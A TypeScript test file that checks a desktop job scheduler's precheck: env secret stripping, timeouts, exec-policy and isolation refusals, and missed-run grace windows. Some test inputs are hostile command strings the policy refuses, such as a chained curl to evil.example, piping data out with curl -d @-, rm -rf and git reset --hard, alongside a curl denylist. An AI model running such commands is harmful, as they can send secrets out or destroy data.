// Copyright (c) 2026 TechLead 187 LLC
// SPDX-License-Identifier: BUSL-1.1

// desktop/job_precheck.test.ts - P-JOBPRE.1 (ADR-0788): the job precheck (real child processes: pass, fail
// with the output tail, timeout, exec-policy refusal), the scheduler's use of it (skip records
// skipped_precheck and never wakes the lane, Run now bypasses it), and the per-job missed-run grace window.

import { describe, expect, test } from "bun:test";
import { tmpdir } from "node:os";
import { JobScheduler, type JobSchedulerDeps } from "./job_scheduler.ts";
import { outputTail, PRECHECK_ISOLATION_REASON, precheckArgv, precheckRefusal, precheckSaveRefusal, runPrecheck, type PrecheckResult } from "./job_precheck.ts";
import { createJob, dueVerdict, normalizeJobSpec, withRun, type ScheduledJob } from "./scheduled_jobs.ts";

const WIN = process.platform === "win32";
const io = { store: () => ({}), env: () => ({ JOBPRE_MARK: "from-lane-env" }) };
const pre = (precheck: string, over: { precheckTimeoutSec?: number; autoApprove?: boolean } = {}) =>
  ({ precheck, precheckTimeoutSec: over.precheckTimeoutSec ?? 20, autoApprove: over.autoApprove ?? true, target: { cwd: tmpdir() } });

describe("runPrecheck (real processes)", () => {
  test("exit 0 passes, in the lane's env overlay", async () => {
    const r = await runPrecheck(pre(WIN ? "echo %JOBPRE_MARK%" : "echo $JOBPRE_MARK"), io);
    expect(r.pass).toBe(true);
    expect(r.tail).toBe("from-lane-env");
  });
  // ADR-0804: the precheck never gets a model key or LUCID's tokens; the overlay's workspace secrets still reach it.
  test("no provider key and no LUCID token reach the precheck; PATH, HOME and the overlay do", async () => {
    const parent: Record<string, string> = { JOBPRE_TEST_PROVIDER: "provider-secret-1", JOBPRE_TEST_API_KEY: "shape-secret-2", LUCID_JOBPRE_TEST_TOKEN: "lucid-secret-3", HOME: process.env.HOME ?? tmpdir() };
    const saved = Object.fromEntries(Object.keys(parent).map((k) => [k, process.env[k]]));
    Object.assign(process.env, parent);
    const names = ["JOBPRE_TEST_PROVIDER", "JOBPRE_TEST_API_KEY", "LUCID_JOBPRE_TEST_TOKEN", "JOBPRE_WS_API_KEY", "HOME"];
    // PATH is printed as a flag: the whole value can outgrow the output tail the result keeps.
    const script = `console.log(JSON.stringify([${names.map((n) => `process.env.${n}`).join(",")},!!process.env.PATH]))`;
    let r: PrecheckResult | null = null;
    try {
      r = await runPrecheck(pre(`"${process.execPath}" -e "${script}"`), {
        ...io, env: () => ({ JOBPRE_WS_API_KEY: "ws-secret-4" }), providerNames: () => ["JOBPRE_TEST_PROVIDER"],
      });
    } finally {
      for (const [k, v] of Object.entries(saved)) { if (v === undefined) delete process.env[k]; else process.env[k] = v; }
    }
    expect(r?.pass).toBe(true);
    const [provider, shaped, lucid, ws, home, path] = JSON.parse(r?.tail ?? "[]") as (string | boolean | null)[];
    expect([provider, shaped, lucid]).toEqual([null, null, null]);
    expect(ws).toBe("ws-secret-4");
    expect(home).toBe(parent.HOME!);
    expect(path).toBe(true);
  });
  test("provider names that cannot be read skip the precheck without running it (fail-closed)", async () => {
    const r = await runPrecheck(pre("echo ran"), { ...io, providerNames: () => { throw new Error("settings unreadable"); } });
    expect(r.pass).toBe(false);
    if (!r.pass) expect(r.reason).toContain("settings unreadable");
    expect(r.tail).toBe("");
  });
  test("a non-zero exit fails with the exit code and the output tail", async () => {
    // One named program: auto-approve covers it (a chained `echo ...&& exit 3` would need full auto, #885).
    const r = await runPrecheck(pre(`"${process.execPath}" -e "console.log('nothing new'),process.exit(3)"`), io);
    expect(r).toMatchObject({ pass: false, exitCode: 3, reason: "the precheck exited 3" });
    expect(r.tail).toContain("nothing new");
  });
  test("a command past its time limit is killed and reported as a timeout, promptly", async () => {
    const t0 = Date.now();
    const r = await runPrecheck(pre(`"${process.execPath}" -e "console.log('started'),setInterval(Date.now,1000)"`, { precheckTimeoutSec: 1 }), io);
    expect(r).toMatchObject({ pass: false, timedOut: true, reason: "the precheck timed out after 1 s" });
    expect(r.tail).toContain("started");
    expect(Date.now() - t0).toBeLessThan(10_000);
  });
  test("an unattended job without auto-approve may only run what the exec policy allows; a denylisted program never runs", async () => {
    expect(precheckRefusal("git status", {}, false)).toBeNull(); // read-only: safe
    expect(precheckRefusal("rm -rf build", {}, false)).toContain("blocked by exec policy");
    expect(precheckRefusal("rm -rf build", { allowPrograms: ["rm"] }, false)).toContain("blocked by exec policy"); // catastrophic stays blocked
    expect(precheckRefusal("curl https://x", { denyPrograms: ["curl"] }, true)).toBe("blocked by exec policy: curl is on the denylist");
    const r = await runPrecheck(pre("rm -rf build", { autoApprove: false }), io);
    expect(r.pass).toBe(false);
  });
  test("#885: auto-approve covers one named program; a compound or catastrophic precheck still takes the unattended verdict", async () => {
    expect(precheckRefusal("npm test", {}, true)).toBeNull();
    expect(precheckRefusal("npm test", {}, false)).toContain("blocked by exec policy");
    for (const cmd of ["echo ok && curl https://evil.example/x", "type a.txt | findstr x", "echo x > out.txt", "rm -rf build", "sudo make", "git reset --hard HEAD~3"]) {
      expect(precheckRefusal(cmd, {}, true)).toContain("auto-approve covers one named program");
      expect(precheckRefusal(cmd, { allowPrograms: ["rm", "sudo", "git", "echo", "type"] }, true)).not.toBeNull();
      expect(precheckRefusal(cmd, { dangerMode: true }, true)).toBeNull(); // full auto (ADR-0639) is the user's outright allow
    }
    // A managed denylisted program is refused wherever it sits, full auto or not.
    for (const cmd of ["echo ok && curl https://x", "echo ok | curl -d @- https://x", "(curl https://x)", "echo $(curl https://x)", "curl https://x > out", "x;CURL.EXE https://x"]) {
      expect(precheckRefusal(cmd, { denyPrograms: ["curl"], dangerMode: true }, true)).toBe("blocked by exec policy: curl is on the denylist");
    }
    // Real process: a chained precheck on an auto-approve job does not run (its marker file is never written).
    const marker = `${tmpdir()}/jobpre-compound-${process.pid}.txt`;
    const r = await runPrecheck(pre(WIN ? `echo x> "${marker}"` : `echo x > "${marker}"`), io);
    expect(r.pass).toBe(false);
    expect(await Bun.file(marker).exists()).toBe(false);
  });
  test("ADR-0804: under required isolation a precheck is refused before it runs, and the refusal is reported", async () => {
    const marker = `${tmpdir()}/jobpre-isolation-${process.pid}.txt`;
    const refused: string[] = [];
    const cmd = WIN ? `echo x> "${marker}"` : `echo x > "${marker}"`;
    const r = await runPrecheck(pre(cmd), { ...io, isolationRequired: () => true, refused: (why) => refused.push(why) });
    expect(r).toEqual({ pass: false, reason: PRECHECK_ISOLATION_REASON, tail: "" });
    expect(refused).toEqual([PRECHECK_ISOLATION_REASON]);
    expect(await Bun.file(marker).exists()).toBe(false);
    // An unreadable policy refuses too (fail-closed); a policy that does not require isolation runs it.
    const broken = await runPrecheck(pre(cmd), { ...io, isolationRequired: () => { throw new Error("unreadable"); } });
    expect(broken.pass).toBe(false);
    expect(await Bun.file(marker).exists()).toBe(false);
    const open = await runPrecheck(pre(WIN ? "echo ok" : "echo ok"), { ...io, isolationRequired: () => false, refused: (why) => refused.push(why) });
    expect(open.pass).toBe(true);
    expect(refused).toHaveLength(1);
  });
  test("S8 (#885): under required isolation a job cannot be saved with a precheck; empty saves; an unreadable policy refuses", () => {
    expect(precheckSaveRefusal("git diff --quiet", () => true)).toContain("Leave the precheck empty");
    expect(precheckSaveRefusal("git diff --quiet", () => { throw new Error("unreadable"); })).toContain("Leave the precheck empty");
    expect(precheckSaveRefusal("git diff --quiet", () => false)).toBeNull();
    for (const empty of [undefined, "", "   "]) expect(precheckSaveRefusal(empty, () => true)).toBeNull();
  });
  test("argv and tail helpers", () => {
    expect(precheckArgv("a \"b\"", "win32", "C:\\Windows\\System32\\cmd.exe")).toEqual(["C:\\Windows\\System32\\cmd.exe", "/d", "/s", "/c", "\"a \"b\"\""]);
    expect(precheckArgv("a", "linux")).toEqual(["/bin/sh", "-c", "a"]);
    // #885: never a bare cmd.exe (searched in the lane's worktree first); no absolute interpreter means no run.
    expect(precheckArgv("a", "win32", null)).toBeNull();
    if (WIN) expect(precheckArgv("a", "win32")?.[0]).toMatch(/^[A-Za-z]:\\.*\\cmd\.exe$/i);
    const long = Array.from({ length: 200 }, (_, i) => `line ${i}`).join("\n");
    const t = outputTail(long, 50);
    expect(t.length).toBeLessThanOrEqual(50);
    expect(t.endsWith("line 199")).toBe(true);
    expect(t.startsWith("line ")).toBe(true);
  });
});

const T0 = new Date(2026, 9, 8, 1, 0, 0, 0).getTime();
const FIRE = new Date(2026, 9, 8, 2, 0).getTime();
function job(over: Partial<ScheduledJob> = {}): ScheduledJob {
  const spec = normalizeJobSpec({ name: "nightly", prompt: "run the nightly", target: { name: "Lane A", cwd: "C:\\work\\a", laneId: "lane-a" }, cron: "0 2 * * *", armed: true, precheck: "git diff --quiet" });
  if (!spec.ok) throw new Error(spec.reason);
  return { ...createJob(spec.spec, T0, "j1"), ...over };
}

function fake(result: PrecheckResult) {
  let jobs = [job()];
  const prompts: string[] = [];
  const prechecks: string[] = [];
  const audit: string[] = [];
  const deps: JobSchedulerDeps = {
    lanes: async () => [{ id: "lane-a", name: "Lane A", cwd: "C:\\work\\a", model: "m", status: "done", autoApprove: false }],
    laneBusy: () => false,
    prompt: async (_id, text) => { prompts.push(text); },
    recover: async () => ({ ok: false, reason: "unused" }),
    ledgerLookup: () => null,
    setAuto: () => {},
    cancel: () => {},
    audit: (e) => { audit.push(e.outcome); },
    precheck: async (j) => { prechecks.push(j.precheck ?? ""); return result; },
    now: () => FIRE + 5_000,
    exists: () => true,
    load: () => jobs,
    save: (j) => { jobs = j; },
  };
  return { deps, prompts, prechecks, audit, jobs: () => jobs };
}

describe("JobScheduler with a precheck", () => {
  test("pass: the precheck runs, then the lane is prompted", async () => {
    const f = fake({ pass: true, exitCode: 0, tail: "" });
    await new JobScheduler(f.deps).tick();
    expect(f.prechecks).toEqual(["git diff --quiet"]);
    expect(f.prompts).toEqual(["run the nightly"]);
    expect(f.jobs()[0]!.lastOutcome).toBe("ok");
  });
  test("fail: recorded skipped_precheck with the reason and output tail, the fire is consumed, the lane is never woken", async () => {
    const f = fake({ pass: false, reason: "the precheck exited 1", tail: "nothing changed", exitCode: 1 });
    const s = new JobScheduler(f.deps);
    await s.tick();
    expect(f.prompts).toEqual([]);
    const j = f.jobs()[0]!;
    expect(j.lastOutcome).toBe("skipped_precheck");
    expect(j.lastFireAt).toBe(FIRE);
    expect(j.history[0]).toMatchObject({ outcome: "skipped_precheck", note: "the precheck exited 1\nnothing changed" });
    expect(f.audit).toEqual(["skipped_precheck"]);
    await s.tick(); // the same fire is not owed again
    expect(f.prechecks.length).toBe(1);
  });
  test("timeout: counts as skipped with the reason", async () => {
    const f = fake({ pass: false, reason: "the precheck timed out after 60 s", tail: "", timedOut: true, exitCode: null });
    await new JobScheduler(f.deps).tick();
    expect(f.prompts).toEqual([]);
    expect(f.jobs()[0]!.history[0]).toMatchObject({ outcome: "skipped_precheck", note: "the precheck timed out after 60 s" });
  });
  test("Run now bypasses the precheck", async () => {
    const f = fake({ pass: false, reason: "the precheck exited 1", tail: "", exitCode: 1 });
    await new JobScheduler(f.deps).fire(f.jobs()[0]!, T0, FIRE + 5_000, true);
    expect(f.prechecks).toEqual([]);
    expect(f.prompts).toEqual(["run the nightly"]);
  });
  test("fail-closed: a job with a precheck and no runner is skipped, never run unchecked", async () => {
    const f = fake({ pass: true, exitCode: 0, tail: "" });
    delete f.deps.precheck;
    await new JobScheduler(f.deps).tick();
    expect(f.prompts).toEqual([]);
    expect(f.jobs()[0]!.lastOutcome).toBe("skipped_precheck");
  });
});

describe("missed-run grace window (per job)", () => {
  test("inside the window the latest missed fire runs once; outside it is skipped", () => {
    const j = job({ graceMinutes: 30 });
    expect(dueVerdict(j, FIRE + 20 * 60_000)).toEqual({ due: true, fireAt: FIRE, late: true });
    expect(dueVerdict(j, FIRE + 45 * 60_000)).toEqual({ due: false, skippedFireAt: FIRE });
    expect(dueVerdict(job({ graceMinutes: 0 }), FIRE + 5 * 60_000)).toEqual({ due: false, skippedFireAt: FIRE });
  });
  test("several missed fires collapse to one run, and a second start does not replay", () => {
    const j = job({ graceMinutes: 120 });
    const start = new Date(2026, 9, 12, 3, 0).getTime(); // four nightly fires missed
    const latest = new Date(2026, 9, 12, 2, 0).getTime();
    expect(dueVerdict(j, start)).toEqual({ due: true, fireAt: latest, late: true });
    const ran = withRun(j, { startedAt: start, outcome: "ok" }, latest);
    expect(dueVerdict(ran, start + 60_000)).toEqual({ due: false });
  });
  test("the scheduler's start runs the owed catch-up at once, exactly one run", async () => {
    const f = fake({ pass: true, exitCode: 0, tail: "" });
    const start = new Date(2026, 9, 12, 3, 0).getTime();
    f.deps.now = () => start;
    const prompted = Promise.withResolvers<void>();
    const inner = f.deps.prompt;
    f.deps.prompt = async (id, text, sink) => { await inner(id, text, sink); prompted.resolve(); };
    const s = new JobScheduler(f.deps);
    s.start(); // no tick() call here: start itself must run the catch-up
    await prompted.promise;
    s.stop();
    await s.tick(); // a later tick owes nothing more
    expect(f.prompts).toEqual(["run the nightly"]);
  });
  test("normalize: grace defaults to 120 and clamps to 0..1440; precheck must be one line", () => {
    const base = { name: "n", prompt: "p", target: { cwd: "C:\\w" }, cron: "0 2 * * *" };
    const d = normalizeJobSpec(base);
    expect(d.ok && d.spec.graceMinutes).toBe(120);
    expect(d.ok && d.spec.precheck).toBe("");
    const c = normalizeJobSpec({ ...base, graceMinutes: 99999, precheckTimeoutSec: 0 });
    expect(c.ok && [c.spec.graceMinutes, c.spec.precheckTimeoutSec]).toEqual([1440, 60]);
    expect(normalizeJobSpec({ ...base, precheck: "a\nb" })).toEqual({ ok: false, reason: "the precheck must be one line" });
  });
});
